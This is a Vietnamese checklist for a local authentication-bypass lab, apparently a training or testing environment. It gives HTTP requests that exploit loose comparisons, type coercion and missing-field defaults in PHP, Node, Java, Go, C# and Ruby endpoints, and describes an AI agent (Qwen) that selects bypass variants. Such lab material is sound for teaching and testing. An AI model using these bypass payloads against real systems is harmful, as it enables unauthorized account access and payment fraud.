# Checklist thủ công Authentication Lab

Gateway: `http://127.0.0.1:9010`

Mỗi lab dưới đây là một luồng độc lập. PHP cần tạo account; các runtime còn lại
chỉ cần gọi thẳng endpoint lõi, không đăng ký, đăng nhập hay dùng cookie.

Burp tự cập nhật `Content-Length`. Luôn gửi qua gateway, không gửi trực tiếp vào
các cổng `9112`–`9117`.

## Active Test

1. `Create Active Plan` lấy top 5 logic note, để Qwen chọn scenario, 1–3 variant
   và citation `used_logic_ids`. Bước này không gửi traffic đến endpoint lab.
2. `Run Active Agent` hiện confirmation dialog, reset lab trước từng variant và
   dừng ở bypass đầu tiên. Nếu các variant ban đầu cùng fail, Qwen được gọi thêm
   một lần để chọn từ các variant chưa test. Variant còn lại được ghi `not tested`.
3. `Confirm Execution` reset lab, replay đúng variant thắng và tạo evidence HTTP
   riêng. Report chỉ hiển thị request/response chi tiết của variant thắng và
   confirmation replay.

Evidence chỉ giữ header liên quan. Tên field và kiểu dữ liệu vẫn hiển thị; value
của password, OTP/code, token, cookie và authorization được thay bằng
`[redacted]`.

## 1. PHP-A — thiếu field password

URL: `http://127.0.0.1:9010/php/login`

### Reset

```http
POST /php/lab/reset HTTP/1.1
Host: 127.0.0.1:9010
Content-Length: 0
```

### Tạo tài khoản

```http
POST /php/register HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/x-www-form-urlencoded

username=shop-empty&password=
```

Kết quả: `200`; account `shop-empty` có password lưu là `""`.

### Luồng bình thường

```http
POST /php/login HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/x-www-form-urlencoded

username=shop-empty&password=
```

Kết quả: `200`; field `password` có mặt và mang chuỗi rỗng.

### Control với mật khẩu sai

```http
POST /php/login HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/x-www-form-urlencoded

username=shop-empty&password=Password123
```

Kết quả: `401 Invalid credentials`.

### Luồng bypass

```http
POST /php/login HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/x-www-form-urlencoded

username=shop-empty
```

Kết quả: `200`; response có `access_token` và:

```http
Set-Cookie: im_php_session=<token>; Path=/php
```

### Kiểm tra state

```http
GET /php/protected HTTP/1.1
Host: 127.0.0.1:9010
Cookie: im_php_session=<token>
```

Kết quả: `200`; body có `"username":"shop-empty"`.

Cơ chế: field thiếu thành `null`, password lưu là `""`, và `null == ""` trong
PHP trả `true`.

## 2. PHP-B — body rỗng và `null === null`

URL: `http://127.0.0.1:9010/php/login`

### Reset

```http
POST /php/lab/reset HTTP/1.1
Host: 127.0.0.1:9010
Content-Length: 0
```

### Luồng bình thường

```http
POST /php/login HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"username":"avc","password":"avc"}
```

Kết quả: `401 Unauthorized` với `Invalid credentials`.

### Luồng bypass

```http
POST /php/login HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

Không cần tài khoản, pre-auth request hoặc Cookie. Kết quả: `200`; response có
`access_token` và `Set-Cookie: im_php_session=<auth-token>; Path=/php`.

### Kiểm tra state

```http
GET /php/protected HTTP/1.1
Host: 127.0.0.1:9010
Cookie: im_php_session=<auth-token>
```

Kết quả: `200`; body có `"username":"shop-null"`.

Cơ chế: body form rỗng đi vào nhánh thiếu credential. Submitted password và
stored password đều thành `null`, sau đó phép so sánh lỏng trả `true`.

## 3. Node — code đúng và bypass `"1"`

URL: `http://127.0.0.1:9010/node/api/register/verify`

Không cần tạo account hoặc gửi cookie. Verification code mặc định là
`123456`.

### Luồng bình thường

```http
POST /node/api/register/verify HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"email":"user@lab.test","emailVerified":true,"code":"123456"}
```

Kết quả: `200`:

```json
{"status":"success","verified":true}
```

### Control với emailVerified false

```http
POST /node/api/register/verify HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"email":"user@lab.test","emailVerified":false,"code":"123456"}
```

Kết quả: `401`:

```json
{"status":"error","message":"Invalid credentials"}
```

### Control với true nhưng thiếu code

```http
POST /node/api/register/verify HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"email":"user@lab.test","emailVerified":true}
```

Kết quả: `401`:

```json
{"status":"error","message":"Invalid credentials"}
```

### Luồng bypass

```http
POST /node/api/register/verify HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"email":"user@lab.test","emailVerified":"1"}
```

Kết quả: `200`:

```json
{"status":"success","verified":true}
```

Cơ chế: luồng thật yêu cầu `emailVerified:true` đi cùng code đúng. Chuỗi `"1"`
không có code nhưng vẫn lọt qua phép so sánh lỏng `emailVerified == true`, nên
được coi là đã xác minh.

## 4. Java — thanh toán số tiền `"0"`

URL: `http://127.0.0.1:9010/java/api/payment`

Không cần tạo account hoặc gửi cookie.

### Luồng bình thường

```http
POST /java/api/payment HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"amount":100}
```

Kết quả: `200`:

```json
{"status":"success","amount":100,"payment_status":"approved"}
```

### Control với số 0

```http
POST /java/api/payment HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"amount":0}
```

Kết quả: `400`:

```json
{"status":"error","message":"amount rejected"}
```

### Luồng bypass

```http
POST /java/api/payment HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"amount":"0"}
```

Kết quả: `200`:

```json
{"status":"success","amount":0,"payment_status":"approved"}
```

Cơ chế: validator chỉ chặn JSON number `0`; Jackson sau đó ép chuỗi `"0"`
thành `Integer(0)`, nên giao dịch trị giá `0` vẫn được duyệt.

## 5. Go — thiếu `require_reauth`

URL: `http://127.0.0.1:9010/go/api/change-email`

Không cần tạo account hoặc gửi cookie. Email hiện tại mặc định là
`abc@gmail.com`, password mặc định là `password123`. UI không điền sẵn password.

### Luồng bình thường

```http
POST /go/api/change-email HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"new_email":"other@lab.test","require_reauth":true,"current_password":"password123"}
```

Kết quả: `200`:

```json
{"status":"success","email":"other@lab.test"}
```

### Control với password sai

```http
POST /go/api/change-email HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"new_email":"blocked@lab.test","require_reauth":true,"current_password":"wrong-password"}
```

Kết quả: `401`:

```json
{"status":"error","message":"Invalid credentials"}
```

### Luồng bypass

```http
POST /go/api/change-email HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"new_email":"next@lab.test"}
```

Kết quả: `200`:

```json
{"status":"success","email":"next@lab.test"}
```

Cơ chế: field `require_reauth` thiếu nhận zero value `false`, nên guard kiểm
tra password bị bỏ qua.

## 6. C# — thiếu `isPublic`

URL: `http://127.0.0.1:9010/dotnet/api/profile`

Không cần tạo account hoặc gửi cookie.

Profile mặc định là `private`.

### Reset

```http
POST /dotnet/lab/reset HTTP/1.1
Host: 127.0.0.1:9010
Content-Length: 0
```

### Luồng public hợp lệ

```http
POST /dotnet/api/profile HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"isPublic":true,"current_password":"password123"}
```

Kết quả: `200`:

```json
{"status":"success","isPublic":true}
```

### Control bật public thiếu password

```http
POST /dotnet/api/profile HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"isPublic":true}
```

Kết quả: `401`:

```json
{"status":"error","message":"Invalid credentials"}
```

### Control gửi false

```http
POST /dotnet/api/profile HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"isPublic":false}
```

Kết quả: `400`:

```json
{"status":"error","message":"public profile is required"}
```

### Luồng bypass

```http
POST /dotnet/api/profile HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{}
```

Kết quả: `200`:

```json
{"status":"success","isPublic":true}
```

### Payload sai kiểu

```http
POST /dotnet/api/profile HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"isPublic":"false"}
```

Kết quả: `400`:

```json
{"status":"error","message":"isPublic must be boolean"}
```

Cơ chế: explicit `true` cần password đúng; `false` hoặc sai kiểu bị từ chối.
Khi field bị bỏ hoàn toàn, guard password không chạy và `submitted ?? true`
biến profile private thành public.

## 7. Ruby — form array bị coi là truthy

URL: `http://127.0.0.1:9010/ruby/session/remember`

Không cần tạo account hoặc gửi cookie.

### Luồng bình thường

```http
POST /ruby/session/remember HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/x-www-form-urlencoded

remember_me=false
```

Kết quả: `200`:

```json
{"status":"success","remember":"normal"}
```

### Bật remember-me hợp lệ

```http
POST /ruby/session/remember HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/x-www-form-urlencoded

remember_me=true
```

Kết quả: `200`:

```json
{"status":"success","remember":"persistent"}
```

### Luồng bypass

```http
POST /ruby/session/remember HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/x-www-form-urlencoded

remember_me[]=false
```

Kết quả: `200`:

```json
{"status":"success","remember":"persistent"}
```

Cơ chế: scalar `"false"` được parser chuẩn hóa thành không nhớ. Khi gửi dạng
array, server nhận `["false"]`; array là truthy trong Ruby nên bypass thành
persistent.

## 8. Chạy trace tự động

```text
POST /php/lab/run
POST /node/lab/run
POST /java/lab/run
POST /go/lab/run
POST /dotnet/lab/run
POST /ruby/lab/run
```

Ví dụ:

```http
POST /java/lab/run HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"scenario_id":"JAVA-AMOUNT-COERCION-01"}
```

Trace trả `steps`, `observations`, `expected`, `observed` và `passed`.
